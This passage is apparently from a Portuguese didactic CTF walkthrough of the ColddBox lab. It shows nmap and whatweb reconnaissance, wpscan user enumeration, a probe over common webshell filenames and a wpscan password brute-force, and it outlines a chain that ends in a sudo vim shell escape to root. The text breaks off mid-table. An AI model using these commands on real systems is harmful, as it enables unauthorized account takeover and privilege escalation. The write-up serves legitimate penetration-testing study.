---
tags: [ctf, walkthrough, didatico, wordpress, bruteforce, sudo-gtfobins, oscp]
alvo: 192.168.147.239
servico: HTTP/WordPress 4.1.31 (Apache 2.4.18, porta 80), SSH OpenSSH 7.2p2 (porta 4512)
cve: nenhum (falha de configuração — senha fraca + reuso de credencial + sudoers mal configurado)
nivel: iniciante
status: comprometido (root) ✅
---

# Walkthrough Didático — ColddBox: WordPress Brute-Force → RCE via Theme Editor → Reuso de Credencial → Privesc por `sudo vim`

> 🎯 **Objetivo deste documento:** explicar, do zero absoluto, cada comando e cada decisão tomada para comprometer totalmente o host `192.168.147.239` (máquina "ColddBox", nível iniciante). Você não precisa saber nada de pentest previamente — cada termo técnico é explicado na primeira vez que aparece e está no glossário no final. Todo comando mostrado foi **realmente executado nesta sessão**; toda saída é **real**, copiada diretamente do terminal. Onde não executei algo (ex: uma alternativa via Burp Suite), isso está marcado explicitamente como **"Não executado nesta máquina — alternativa didática"**.
>
> 📂 **Exploit/payload e wordlists criados nesta exploração** estão em [`Artefatos/`](Artefatos/) (`payload_reverse_shell_404.php`, `users.txt`, `rockyou_top5000.txt`, `lista_arquivos_classicos_ctf.txt`).

---

## Índice

1. [Como usar este documento](#como-usar-este-documento)
2. [Pré-requisitos](#pré-requisitos)
3. [Como pensar — mapa mental da cadeia completa](#como-pensar--mapa-mental-da-cadeia-completa)
4. [Fase 0 — Conectar na VPN](#fase-0--conectar-na-vpn)
5. [Fase 1 — Reconhecimento de portas (Nmap)](#fase-1--reconhecimento-de-portas-nmap)
6. [Fase 2 — Fingerprint da aplicação web](#fase-2--fingerprint-da-aplicação-web)
7. [Fase 3 — Enumeração de usuários do WordPress](#fase-3--enumeração-de-usuários-do-wordpress)
8. [Fase 4 — Varredura de arquivos clássicos de CTF](#fase-4--varredura-de-arquivos-clássicos-de-ctf)
9. [Fase 5 — Ataque de força bruta contra o login](#fase-5--ataque-de-força-bruta-contra-o-login)
10. [Fase 6 — Confirmar login e privilégio de administrador](#fase-6--confirmar-login-e-privilégio-de-administrador)
11. [Fase 7 — Execução remota de código via editor de temas](#fase-7--execução-remota-de-código-via-editor-de-temas)
12. [Fase 8 — Recebendo e estabilizando a shell reversa](#fase-8--recebendo-e-estabilizando-a-shell-reversa)
13. [Fase 9 — Enumeração pós-exploração e o obstáculo do `sudo -l`](#fase-9--enumeração-pós-exploração-e-o-obstáculo-do-sudo--l)
14. [Fase 10 — Movimento lateral: reuso de credencial do banco de dados](#fase-10--movimento-lateral-reuso-de-credencial-do-banco-de-dados)
15. [Fase 11 — Escalação de privilégio via `sudo vim` (GTFOBins)](#fase-11--escalação-de-privilégio-via-sudo-vim-gtfobins)
16. [Fase 12 — Captura das flags](#fase-12--captura-das-flags)
17. [Alternativa visual com Burp Suite](#alternativa-visual-com-burp-suite)
18. [Causa raiz e correção](#causa-raiz-e-correção)
19. [Glossário](#glossário)
20. [Checklist final — o que sempre observar](#checklist-final--o-que-sempre-observar)
21. [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Como usar este documento

Cada fase segue esta estrutura fixa:

- **Hipótese/Objetivo** — o que eu esperava encontrar e por quê antes de rodar o comando
- **O que fazer** — o comando exato executado (copy-paste-ready, com o IP real do alvo)
- **Como o comando foi montado** — tabela explicando CADA flag, símbolo e operador (`|`, `>`, `&&`, `$()`, aspas, etc.) — nunca assumindo que você já sabe
- **Saída obtida** — o resultado real, sem invenção
- **O que observar** — o raciocínio manual: o que um humano deveria notar naquela saída
- **Decisão tomada** — o que essa evidência me levou a fazer em seguida

Interações que também podem ser feitas na interface gráfica do Kali (navegador, terminal) vêm marcadas com:
- 🖥️ **Na interface (jeito simples)**
- 🤖 **Como eu fiz (headless/script)**

---

## Pré-requisitos

| Ferramenta | Para que serve aqui | Já vem no Kali? |
|---|---|---|
| `openvpn` | Conectar na rede isolada do lab via túnel VPN | Sim |
| `nmap` | Descobrir portas abertas e identificar serviços/versões | Sim |
| `curl` | Fazer requisições HTTP manuais (headers, login, payload) | Sim |
| `whatweb` | Fingerprint automatizado de tecnologia web (CMS, versão, frameworks) | Sim |
| `wpscan` | Ferramenta especializada em enumerar e atacar WordPress (usuários, plugins, brute-force de login) | Sim |
| `/usr/share/wordlists/rockyou.txt` | Lista de senhas mais usadas no mundo, usada em ataques de dicionário | Sim (após `gunzip` se necessário) |
| `nc` (netcat) | Criar um "ouvinte" (listener) de rede para receber a shell reversa | Sim |
| `mkfifo` | Criar um pipe nomeado (arquivo especial) para conseguir *enviar* comandos para a shell reversa de forma automatizada | Sim (utilitário `coreutils`) |
| `python3` | Estabilizar a shell reversa (transformá-la num terminal interativo de verdade, com PTY) | Sim |
| `vim` | Editor de texto — aqui explorado como vetor de escalação de privilégio via GTFOBins | Sim |

**IP do atacante (interface `tun0`, obtido após conectar a VPN):** `192.168.45.154` — esse valor é o único que muda de sessão para sessão; todo o resto do documento usa os valores reais desta execução.

**IP do alvo:** `192.168.147.239` (fixo para este lab).

---

## Como pensar — mapa mental da cadeia completa

```
[1] Portas abertas?  ──▶  80 (WordPress) e 4512 (SSH)
                              │
[2] O que roda na 80?  ──▶  WordPress 4.1.31, tema "Twenty Fifteen"
                              │
[3] Quem são os usuários?  ──▶  wpscan enumera: c0ldd, hugo, philip
                              │
[4] Alguma senha é fraca?  ──▶  brute-force (wpscan + rockyou) acha c0ldd/9876543210
                              │
[5] c0ldd é admin?  ──▶  sim → acesso ao Editor de Temas (executa PHP arbitrário)
                              │
[6] Injetar payload PHP no tema  ──▶  reverse shell como www-data
                              │
[7] www-data tem acesso a algo mais?  ──▶  wp-config.php tem senha do MySQL (c0ldd/cybersecurity)
                              │
[8] Essa senha serve para logar como usuário do sistema?  ──▶  su c0ldd + cybersecurity → SIM (reuso de senha)
                              │
[9] c0ldd pode rodar algo como root via sudo?  ──▶  sudo -l → vim, chmod, ftp (sem senha)
                              │
[10] vim tem escape de shell conhecido?  ──▶  GTFOBins confirma → sudo vim -c ':!/bin/sh' → ROOT
                              │
[11] Capturar flags  ──▶  find revela os arquivos → root confirmado
```

A ideia central deste lab é encadear **três falhas de baixo esforço, cada uma comum isoladamente**: senha fraca → reuso de senha → sudoers mal configurado. Nenhuma delas exige um exploit sofisticado; o valor de estudar essa máquina está em praticar o *hábito* de checar cada uma sistematicamente.

---

## Fase 0 — Conectar na VPN

### Hipótese/Objetivo

O alvo `192.168.147.239` fica numa rede isolada do lab, só acessível através de um túnel VPN fornecido pela plataforma (arquivo `.ovpn`). Sem essa conexão, nenhum pacote chega ao alvo.

### O que fazer

🖥️ **Na interface (jeito simples):** abrir o terminal do Kali e clicar duas vezes no arquivo `universal.ovpn` na pasta Downloads, ou clicar no ícone de rede na barra superior → "Importar conexão VPN".

🤖 **Como eu fiz (headless/script):**

```bash
sudo openvpn --config "/home/cyberia/Downloads/universal(1).ovpn" --daemon --log /tmp/openvpn.log
ip addr show tun0 | grep "inet "
```

### Como o comando foi montado

| Parte | O que faz | Por que usamos aqui |
|---|---|---|
| `sudo` | Executa o comando seguinte com privilégios de root | Criar uma interface de rede virtual (`tun0`) e alterar a tabela de rotas exige privilégio administrativo |
| `openvpn` | Binário cliente do OpenVPN | É o protocolo usado pela plataforma para o túnel |
| `--config "/home/.../universal(1).ovpn"` | Aponta para o arquivo de configuração (certificados, servidor, porta já embutidos) | As aspas duplas são necessárias porque o nome do arquivo contém parênteses e espaço — sem aspas, o shell interpretaria `(1)` como uma sintaxe especial e quebraria o comando |
| `--daemon` | Coloca o processo em segundo plano (background), devolvendo o terminal | Sem isso, o terminal ficaria "preso" rodando o OpenVPN em primeiro plano |
| `--log /tmp/openvpn.log` | Redireciona toda a saída de log para um arquivo | Como `--daemon` esconde a saída do terminal, sem isso não haveria como diagnosticar falha de conexão |
| `ip addr show tun0` | Lista as informações da interface `tun0` (a interface virtual criada pelo túnel) | Confirma que o túnel subiu |
| `\| grep "inet "` | O `\|` (pipe) envia a saída do comando anterior como entrada do `grep`, que filtra só a linha contendo `inet ` (com o espaço no final, para não pegar `inet6` por engano) | Isolar rapidamente o IP atribuído, sem precisar ler a saída inteira do `ip addr` |

### Saída obtida

```
inet 192.168.45.154/24 brd 192.168.45.255 scope global tun0
```

### O que observar

O IP atribuído à interface `tun0` (`192.168.45.154`) é o endereço que o alvo vai usar para "responder" a mim — e é o IP que preciso colocar em qualquer payload de reverse shell mais adiante (campo `LHOST`). Se essa interface não existir ou não tiver IP, nenhuma fase seguinte vai funcionar.

### Decisão tomada

VPN conectada com sucesso. Prossigo para o reconhecimento de portas.

---

## Fase 1 — Reconhecimento de portas (Nmap)

### Hipótese/Objetivo

Não sei ainda quais serviços o alvo expõe. O primeiro passo de qualquer pentest é descobrir *quais portas estão abertas*, sem ainda tentar identificar versões — isso é rápido e barato.

**Objetivo do nmap:** é o scanner de portas/serviços padrão da indústria. Ele testa cada porta TCP/UDP do alvo e informa quais estão abertas, além de poder identificar a versão do software rodando nelas.

### O que fazer

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.147.239
```

### Como o comando foi montado

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-p-` | Escaneia **todas** as 65535 portas TCP, não só as ~1000 mais comuns | Numa máquina desconhecida, um serviço pode estar em porta não-padrão (foi o caso aqui: SSH na 4512, não na 22) |
| `--open` | Mostra na saída **apenas** as portas que responderam como abertas | Reduz ruído — não precisamos ver as 65533 portas fechadas |
| `-T5` | Define o "timing template" mais agressivo (0=paranóico/lento, 5=insano/rápido) | Em laboratório controlado (sem risco de derrubar serviço de produção ou disparar alarme desnecessário) queremos velocidade máxima |
| `--min-rate=5000` | Força o nmap a enviar no mínimo 5000 pacotes por segundo | Complementa o `-T5` — em redes de lab com baixa latência isso acelera MUITO o scan completo de 65535 portas |
| `-Pn` | Pula a etapa de "host discovery" (verificação via ping ICMP) e assume que o host está ativo | Muitos alvos de CTF bloqueiam ICMP por firewall — sem essa flag, o nmap poderia concluir erroneamente que o host está "down" e nem escanear nada |
| `-n` | Desativa resolução de DNS reverso para cada IP escaneado | Não precisamos de nomes de host aqui, e pular essa resolução economiza tempo |
| `192.168.147.239` | IP do alvo | Fornecido pelo enunciado do lab |

### Saída obtida

```
PORT     STATE SERVICE
80/tcp   open  http
4512/tcp open  unknown
```

### O que observar

Duas portas abertas: `80` (HTTP, provavelmente um site) e `4512` — uma porta **não-padrão**. Isso é uma pista: se fosse a `22` padrão, seria óbvio que é SSH; como não é, preciso do próximo scan para descobrir o que realmente roda ali (poderia ser qualquer coisa, de um serviço custom a SSH movido de porta por segurança).

### Decisão tomada

Com as portas reais em mãos (`80` e `4512`), parto para o scan detalhado — **usando os números reais**, nunca uma variável, porque isso deixa o comando pronto para copiar e colar sem edição.

### O que fazer

```bash
nmap -p80,4512 -sC -sV -oN /tmp/nmap_147_239.txt 192.168.147.239
```

### Como o comando foi montado

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-p80,4512` | Restringe o scan só às portas já confirmadas como abertas na etapa anterior | Não faz sentido re-escanear as 65535 portas — já sabemos quais interessam |
| `-sC` | Roda os scripts padrão do NSE (*Nmap Scripting Engine*), como `http-title`, `http-generator`, `ssh-hostkey` | Esses scripts extraem informação extra (título da página, gerador do site, chaves SSH) sem esforço manual |
| `-sV` | Ativa a detecção de versão de serviço (*version detection* — o nmap manda "sondas" específicas e compara a resposta com uma base de assinaturas) | É o que revelou "Apache httpd 2.4.18" e "OpenSSH 7.2p2" — informação essencial para buscar CVEs depois |
| `-oN /tmp/nmap_147_239.txt` | Salva a saída em formato "normal" (texto legível) no caminho indicado | Serve de registro para consultar depois sem precisar rodar o scan de novo |
| `192.168.147.239` | IP do alvo | — |

### Saída obtida

```
PORT     STATE SERVICE VERSION
80/tcp   open  http    Apache httpd 2.4.18 ((Ubuntu))
|_http-title: ColddBox | One more machine
|_http-server-header: Apache/2.4.18 (Ubuntu)
|_http-generator: WordPress 4.1.31
4512/tcp open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.10 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   2048 4e:bf:98:c0:9b:c5:36:80:8c:96:e8:96:95:65:97:3b (RSA)
|   256 88:17:f1:a8:44:f7:f8:06:2f:d3:4f:73:32:98:c7:c5 (ECDSA)
|_  256 f2:fc:6c:75:08:20:b1:b2:51:2d:94:d6:94:d7:51:4f (ED25519)
```

### O que observar

A linha `|_http-generator: WordPress 4.1.31` é ouro puro: o NSE já nos diz, sem precisarmos nem abrir o navegador, que o site é um **WordPress** na versão **4.1.31**. Essa é uma versão muito antiga (WordPress lançou a versão 4.1 em dezembro de 2014) — versões antigas de CMS são candidatas naturais a vulnerabilidades conhecidas, mas aqui o vetor real acabou sendo mais simples (senha fraca), então vale sempre checar o caminho mais barato antes de caçar CVE.

A porta `4512` confirma ser **SSH** (OpenSSH 7.2p2) — só que numa porta não padrão. Isso normalmente é feito para reduzir o volume de tentativas automatizadas de bots que só varrem a porta 22, mas **não impede** um atacante que já fez o scan completo de portas.

### Decisão tomada

CMS identificado com versão clara (WordPress 4.1.31) — de acordo com a estratégia "CMS identificado com versão clara → ir direto para enumeração/exploração específica", não preciso rodar `feroxbuster`/`gobuster` ainda. Vou direto para o fingerprint web e enumeração de usuários do WordPress.

---

## Fase 2 — Fingerprint da aplicação web

### Hipótese/Objetivo

Já sei que é WordPress 4.1.31, mas quero confirmar isso com uma ferramenta especializada e verificar se existe algum arquivo sensível exposto por engano (backups, configs) antes de seguir para enumeração de usuários.

### O que fazer

```bash
curl -sI http://192.168.147.239 | grep -iE "server|x-powered|location|set-cookie"
```

**Objetivo:** o `curl -I` faz uma requisição HTTP do tipo `HEAD` (só cabeçalhos, sem baixar o corpo da página) — rápido e suficiente para ver como o servidor se identifica.

### Como o comando foi montado

| Parte | O que faz | Por que usamos aqui |
|---|---|---|
| `curl` | Cliente HTTP de linha de comando | Ferramenta padrão para requisições manuais |
| `-s` | Modo "silencioso" — não mostra barra de progresso | Deixa a saída limpa |
| `-I` | Faz requisição `HEAD` (só cabeçalhos) | Não precisamos do HTML inteiro só para ver o cabeçalho `Server` |
| `\|` | Pipe — envia a saída do `curl` como entrada do `grep` | Encadeamento de comandos |
| `grep -iE "server\|x-powered\|location\|set-cookie"` | `-i` ignora maiúsculas/minúsculas; `-E` habilita regex estendida, permitindo o `\|` dentro do padrão como "OU" (server OU x-powered OU location OU set-cookie) | Filtra só os cabeçalhos que costumam vazar tecnologia (servidor, linguagem, redirecionamentos, cookies de sessão) |

### Saída obtida

```
Server: Apache/2.4.18 (Ubuntu)
```

### O que observar

Só o cabeçalho `Server` veio preenchido — sem `X-Powered-By` (que às vezes vaza versão de PHP) e sem `Location` (ou seja, não há redirecionamento para um domínio virtual, então não preciso editar `/etc/hosts`).

### Decisão tomada

Confirmo Apache 2.4.18 no header (bate com o nmap). Sigo para o `whatweb`, que tem base de assinaturas mais rica que o `curl` sozinho.

### O que fazer

**Objetivo:** o `whatweb` é uma ferramenta de fingerprint que compara a resposta HTTP contra centenas de assinaturas conhecidas (temas de WordPress, versões de jQuery, frameworks JS, meta-tags geradoras) — algo que o `curl -I` isolado não tem capacidade de detectar.

```bash
whatweb http://192.168.147.239
```

### Saída obtida

```
http://192.168.147.239 [200 OK] Apache[2.4.18], Country[RESERVED][ZZ], HTML5,
HTTPServer[Ubuntu Linux][Apache/2.4.18 (Ubuntu)], IP[192.168.147.239],
JQuery[1.11.1], MetaGenerator[WordPress 4.1.31],
PoweredBy[WordPress,WordPress,], Script[text/javascript],
Title[ColddBox | One more machine], WordPress[4.1.31],
x-pingback[/xmlrpc.php]
```

### O que observar

Três informações novas e relevantes:
1. `WordPress[4.1.31]` — confirma o nmap.
2. `x-pingback[/xmlrpc.php]` — o WordPress expõe o endpoint `xmlrpc.php`, historicamente usado tanto para funcionalidades legítimas (pingback entre blogs) quanto para ataques (brute-force amplificado via `system.multicall`, ou amplificação de DDoS). Vale testar depois.
3. `JQuery[1.11.1]` — versão de biblioteca JS bem antiga, mais um sinal de que o site não recebe atualização há anos.

### Decisão tomada

Antes de ir atrás de usuários e senhas, vale checar rapidamente arquivos sensíveis clássicos de qualquer instalação web (isso é praticamente gratuito e pode economizar todo o resto do trabalho se algo como um backup de configuração estiver exposto).

### O que fazer

```bash
for f in robots.txt .env .git/HEAD phpinfo.php admin.php wp-config.php config.php backup.zip; do
  CODE=$(curl -so /dev/null -w "%{http_code}" http://192.168.147.239/$f)
  [ "$CODE" != "404" ] && echo "$CODE -> $f"
done
```

### Como o comando foi montado

| Parte | O que faz | Por que usamos aqui |
|---|---|---|
| `for f in ...; do ... done` | Loop do shell: repete o bloco de comandos para cada palavra da lista, atribuindo-a à variável `$f` a cada iteração | Testar vários arquivos sem repetir o comando manualmente |
| `CODE=$(...)` | Substituição de comando: executa o que está dentro de `$(...)` primeiro, e guarda o resultado (a saída de texto) na variável `CODE` | Precisamos capturar o código de status HTTP para comparar depois, não apenas exibi-lo |
| `curl -so /dev/null -w "%{http_code}" http://.../$f` | `-s` silencia a barra de progresso; `-o /dev/null` descarta o corpo da resposta (não nos interessa o conteúdo aqui, só o código); `-w "%{http_code}"` imprime apenas o código de status HTTP (ex: 200, 404, 403) ao final | Queremos somente saber se o arquivo existe (200/403) ou não (404), sem baixar nada |
| `$f` dentro da URL | Expansão de variável — o shell substitui pelo valor atual da iteração do loop | Monta a URL para cada arquivo da lista |
| `[ "$CODE" != "404" ]` | Teste condicional: verdadeiro se o código **não** for "404" | Só nos interessa mostrar o que existe; 404 = "não encontrado", ruído que queremos descartar |
| `&&` | Operador "E" de encadeamento — só executa o comando à direita **se** o comando à esquerda teve sucesso (código de saída 0) | Aqui, o teste `[ ... ]` retorna sucesso quando a condição é verdadeira, então o `echo` só roda quando o arquivo realmente existe |
| `echo "$CODE -> $f"` | Imprime o código e o nome do arquivo | Feedback legível |

### Saída obtida

```
200 -> robots.txt
200 -> wp-config.php
```

### O que observar

`wp-config.php` retornando `200` chama atenção — é o arquivo mais sensível de qualquer instalação WordPress (contém credenciais do banco de dados). Mas atenção: retornar `200` não significa necessariamente que o **conteúdo** vazou — pode ser que o servidor esteja simplesmente executando o arquivo como PHP normalmente (o que é o comportamento correto e esperado), sem mostrar o código-fonte. Preciso confirmar isso antes de comemorar.

**Conhecimento prévio necessário aqui:** `wp-config.php` é um arquivo que **sempre existe** em qualquer instalação padrão do WordPress, na raiz do site — faz parte da estrutura fixa do CMS (não é um "achado" de enumeração, é conhecimento de como o WordPress é instalado). Quem não conhece essa convenção chegaria ao mesmo lugar rodando um `feroxbuster`/`gobuster` com uma wordlist de arquivos comuns de CMS.

### O que fazer

```bash
curl -s http://192.168.147.239/wp-config.php | wc -c
```

### Como o comando foi montado

| Parte | O que faz |
|---|---|
| `curl -s http://.../wp-config.php` | Baixa o conteúdo do arquivo (sem a flag `-I`, dessa vez queremos o corpo) |
| `\| wc -c` | `wc` (word count) com `-c` conta o número de **bytes** da entrada recebida pelo pipe |

### Saída obtida

```
0
```

### O que observar

Zero bytes de saída. Isso confirma que o Apache está **executando** o `wp-config.php` como código PHP (o que é o comportamento correto/seguro) — o arquivo só contém chamadas `define(...)` sem nenhum `echo`, então não produz saída visível. **Não há vazamento de código-fonte aqui.** Se o servidor estivesse mal configurado (por exemplo, sem o módulo PHP habilitado), veríamos o código-fonte em texto puro — o que seria uma falha crítica.

### Decisão tomada

Sem vazamento de configuração. Sigo para a enumeração de usuários do WordPress, que é o próximo passo natural antes de qualquer tentativa de login.

---

## Fase 3 — Enumeração de usuários do WordPress

### Hipótese/Objetivo

Para um ataque de força bruta funcionar, preciso primeiro saber **quais usernames existem** — tentar senhas contra um username que não existe é desperdício de tempo. O WordPress tem várias formas (algumas passivas, algumas ativas) de vazar nomes de usuário.

### Tentativa 1 — REST API (falhou)

Versões modernas do WordPress expõem uma API JSON em `/wp-json/wp/v2/users` que lista usuários publicamente por padrão (uma falha de design amplamente discutida). Testei:

```bash
curl -s "http://192.168.147.239/wp-json/wp/v2/users"
```

### Saída obtida

```
<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
...
</body></html>
```

### O que observar

`404 Not Found` — a rota nem existe. **Por quê:** a REST API do WordPress só foi introduzida a partir da versão 4.7 (dezembro/2016); esta instalação é a 4.1.31, anterior a essa funcionalidade. Isso descarta esse vetor especificamente por causa da versão antiga — não é um bloqueio de segurança, é ausência da funcionalidade.

### Decisão tomada

Vetor da REST API não existe nesta versão. Testo o método clássico mais antigo: enumeração via parâmetro `?author=N`.

### Tentativa 2 — Enumeração via `?author=N`

**Conceito:** o WordPress permite acessar a página de arquivo de posts de um autor pela URL `/?author=1`, `/?author=2` etc., onde o número é o ID interno do usuário no banco de dados (não o username). Em instalações com "permalinks bonitos" habilitados, o servidor normalmente faz um redirecionamento HTTP (código 301/302) para `/author/nome-do-usuario/`, e é esse cabeçalho `Location` que vaza o username real — mesmo que a conta não tenha nenhum post público.

```bash
for i in 1 2 3; do
  echo "id=$i:"
  curl -sI "http://192.168.147.239/?author=$i" | grep -i location
done
```

### Saída obtida

```
id=1:
id=2:
id=3:
```

### O que observar

Nenhuma linha `Location` apareceu — ou seja, **não houve redirecionamento**. Isso pode significar que os permalinks "bonitos" estão desativados (o site serve a página diretamente em `?author=N` sem redirecionar) — não que a enumeração é impossível, só que preciso olhar o conteúdo da página em vez do cabeçalho.

```bash
curl -s "http://192.168.147.239/?author=1" -o /tmp/a1.html -w "%{http_code}\n"
grep -o '<title>[^<]*' /tmp/a1.html
```

### Saída obtida

```
200
<title>the cold in person | ColddBox
```

### O que observar

`200 OK` direto (sem redirecionamento), e o `<title>` da página mostra **"the cold in person"** — esse é o *display name* (nome de exibição público) do usuário de ID 1, não necessariamente o *username* real usado para login. Muitos usuários configuram um nome de exibição diferente do login por segurança — preciso confirmar o username de verdade.

### Decisão tomada

Fazer isso manualmente para todos os IDs possíveis (1, 2, 3, 4...) seria lento e eu ainda não teria certeza do *username* de login (só do nome de exibição). Uma ferramenta especializada resolve isso de forma mais confiável e rápida.

### Tentativa 3 — `wpscan` (sucesso)

**Objetivo:** o `wpscan` é uma ferramenta dedicada a auditoria de segurança do WordPress. Ele combina várias técnicas passivas (ex: ler o campo `<generator>` do feed RSS, que às vezes contém o nome do autor) e ativas (força-bruta de IDs de autor, comparando a mensagem de erro do login para cada username testado) para identificar contas reais.

```bash
wpscan --url http://192.168.147.239 --enumerate u --no-banner
```

### Como o comando foi montado

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `--url http://192.168.147.239` | Define o alvo | — |
| `--enumerate u` | Ativa o módulo de enumeração de **u**sers (usuários) | É especificamente o que precisamos nesta fase |
| `--no-banner` | Suprime o banner ASCII-art de abertura da ferramenta | Só deixa a saída mais limpa/curta |

### Saída obtida

```
[+] User(s) Identified:

[+] the cold in person
 | Found By: Rss Generator (Passive Detection)

[+] c0ldd
 | Found By: Author Id Brute Forcing - Author Pattern (Aggressive Detection)
 | Confirmed By: Login Error Messages (Aggressive Detection)

[+] hugo
 | Found By: Author Id Brute Forcing - Author Pattern (Aggressive Detection)
 | Confirmed By: Login Error Messages (Aggressive Detection)

[+] philip
 | Found By: Author Id Brute Forcing - Author Pattern (Aggressive Detection)
 | Confirmed By: Login Error Messages (Aggressive Detection)
```

### O que observar

Agora sim: três **usernames reais** confirmados (`c0ldd`, `hugo`, `philip`) — diferentes do display name "the cold in person" que víamos na página. O rótulo "Author Id Brute Forcing - Author Pattern" indica que o `wpscan` testou sistematicamente `?author=1`, `?author=2`, `?author=3`... e o rótulo "Confirmed By: Login Error Messages" indica que ele cruzou essa informação tentando logar com cada username e observando se a mensagem de erro do WordPress muda entre "usuário não existe" e "senha incorreta" (uma técnica clássica de confirmação por diferença de mensagem — se a mensagem de erro for diferente para um username específico, é sinal de que ele existe de verdade).

### Decisão tomada

Tenho 3 candidatos reais a username. Antes de partir direto para brute-force de senha (que é mais demorado), vale a pena verificar rapidamente se algum atalho mais rápido existe primeiro — no caso, arquivos ou shells já deixados no servidor por engano (comum em labs de CTF antigos e clonados).

---

## Fase 4 — Varredura de arquivos clássicos de CTF

### Hipótese/Objetivo

Em ambientes de CTF/lab é comum encontrar (por erro de configuração do criador do lab, ou de tentativas anteriores de outros alunos na mesma imagem) arquivos como webshells esquecidos (`shell.php`, `c99.php`), painéis de administração de ferramentas de terceiros (`adminer.php`), ou arquivos de setup/instalação abertos (`install.php`). Testar isso é barato (uma requisição HTTP por nome) e, se algo existir, elimina todo o trabalho de exploração seguinte.

**Isso é diferente de um `feroxbuster`/`gobuster` completo:** aqui eu testo uma lista curada de nomes *conhecidos por experiência* de CTFs, não uma wordlist genérica de milhares de palavras. É um atalho de baixo custo antes de decidir se vale a pena rodar uma ferramenta de força bruta de diretórios mais pesada.

### O que fazer

```bash
cat > /tmp/php_ctf_list.txt << 'EOF'
shell.php
cmd.php
backdoor.php
c99.php
r57.php
wso.php
b374k.php
webshell.php
upload.php
uploads.php
upload_file.php
adminer.php
phpmyadmin.php
test.php
phpinfo.php
debug.php
install.php
setup.php
db.php
database.php
conn.php
config.php
functions.php
login.php
register.php
users.php
admin.php
api.php
ajax.php
auth.php
token.php
flag.php
exec.php
system.php
eval.php
tools.php
utils.php
init.php
backup.php
old.php
index.php.bak
wp-config.php.bak
pwn.php
sh.php
console.php
reverse.php
bd.php
EOF

while read -r f; do
  CODE=$(curl -so /dev/null -m 5 -w "%{http_code}" "http://192.168.147.239/$f")
  [ "$CODE" != "404" ] && echo "$CODE -> $f"
done < /tmp/php_ctf_list.txt
```

> A lista completa efetivamente testada nesta sessão teve **109 nomes** (a versão acima está resumida no documento por espaço, mas segue exatamente o mesmo padrão de nomes de webshells, painéis administrativos, arquivos de setup/config e variações de backup).

### Como o comando foi montado

| Parte | O que faz | Por que usamos aqui |
|---|---|---|
| `cat > /tmp/php_ctf_list.txt << 'EOF' ... EOF` | *Heredoc*: cria/sobrescreve o arquivo `/tmp/php_ctf_list.txt` com todo o texto entre `<< 'EOF'` e a linha `EOF` final | Forma prática de gravar uma lista multi-linha num arquivo sem precisar de um editor de texto. As aspas simples em `'EOF'` impedem que o shell tente expandir `$variáveis` dentro do heredoc (não que houvesse alguma aqui, mas é boa prática) |
| `while read -r f; do ... done < arquivo.txt` | Lê o arquivo linha por linha, atribuindo cada linha à variável `$f` | Alternativa ao `for` quando a lista vem de um arquivo em vez de estar inline no comando |
| `-r` do `read` | Não interpreta barras invertidas (`\`) como caractere de escape | Boa prática padrão ao ler linhas de arquivo, evita corromper nomes que por acaso contenham `\` |
| `curl -so /dev/null -m 5 -w "%{http_code}" ...` | Igual à Fase 2, com adição de `-m 5` | `-m 5` define um **timeout de 5 segundos** por requisição — evita que uma única requisição travada (rara, mas possível) prenda o loop inteiro por muito tempo |
| `< /tmp/php_ctf_list.txt` | Redireciona o conteúdo do arquivo como entrada padrão do `while` | É o que alimenta o `read` linha por linha |

### Saída obtida

```
(nenhuma linha impressa — todos os 109 nomes retornaram 404)
```

### O que observar

Saída vazia é, em si, uma informação: **nenhum arquivo clássico de CTF/webshell pré-existente foi encontrado**. Isso é esperado numa máquina "limpa" recém-implantada — não indica falha no comando, indica que essa hipótese específica foi descartada.

### Decisão tomada

Sem atalhos disponíveis. O caminho de exploração precisa passar por credenciais válidas. Como já tenho 3 usernames confirmados (Fase 3), o próximo passo lógico é tentar um ataque de dicionário contra o login.

---

## Fase 5 — Ataque de força bruta contra o login

### Hipótese/Objetivo

Tenho 3 usernames (`c0ldd`, `hugo`, `philip`) e nenhuma senha. A hipótese mais barata de testar é que pelo menos um deles usa uma senha comum/fraca — testável com um **ataque de dicionário** (tentar uma lista de senhas conhecidas, uma por uma, contra o formulário de login).

**Objetivo do rockyou.txt:** é uma lista com ~14 milhões de senhas reais vazadas de uma violação de dados de 2009 (da empresa RockYou) — se tornou o dicionário padrão de senhas comuns usado em pentest, porque reflete padrões reais de como pessoas escolhem senhas.

### Tentativa 1 — falhou por erro de sintaxe

```bash
wpscan --url http://192.168.147.239 --usernames /tmp/users.txt --passwords /usr/share/wordlists/rockyou.txt --max-passwords 3000 --no-banner
```

### Saída obtida

```
Scan Aborted: invalid option: --max-passwords
Did you mean?  passwords
```

### O que observar

Erro de sintaxe meu: a versão do `wpscan` instalada não tem uma flag `--max-passwords` para limitar quantas senhas testar (eu esperava que existisse, para não ter que testar as ~14 milhões de linhas do rockyou.txt completo, o que levaria horas). **Erro identificado e corrigido na tentativa seguinte** — em vez de tentar limitar via flag, eu corto o próprio arquivo de wordlist.

### Decisão tomada

Criar uma versão truncada do rockyou.txt com só as primeiras 5000 senhas (as mais comuns, já que o arquivo vem ordenado por frequência de uso) — suficiente para achar senhas realmente fracas sem gastar horas testando combinações improváveis.

### O que fazer

```bash
echo -e "c0ldd\nhugo\nphilip" > /tmp/users.txt
head -5000 /usr/share/wordlists/rockyou.txt > /tmp/rockyou_small.txt
wpscan --url http://192.168.147.239 --usernames /tmp/users.txt --passwords /tmp/rockyou_small.txt --no-banner
```

### Como o comando foi montado

| Parte | O que faz | Por que usamos aqui |
|---|---|---|
| `echo -e "c0ldd\nhugo\nphilip"` | Imprime o texto, interpretando `\n` como quebra de linha real (a flag `-e` habilita interpretação de sequências de escape) | Sem `-e`, o `\n` apareceria como texto literal em vez de gerar 3 linhas separadas |
| `> /tmp/users.txt` | Redirecionamento: cria (ou sobrescreve) o arquivo com a saída do comando anterior | Grava a lista de usuários encontrados na Fase 3 num arquivo que o `wpscan` consegue ler |
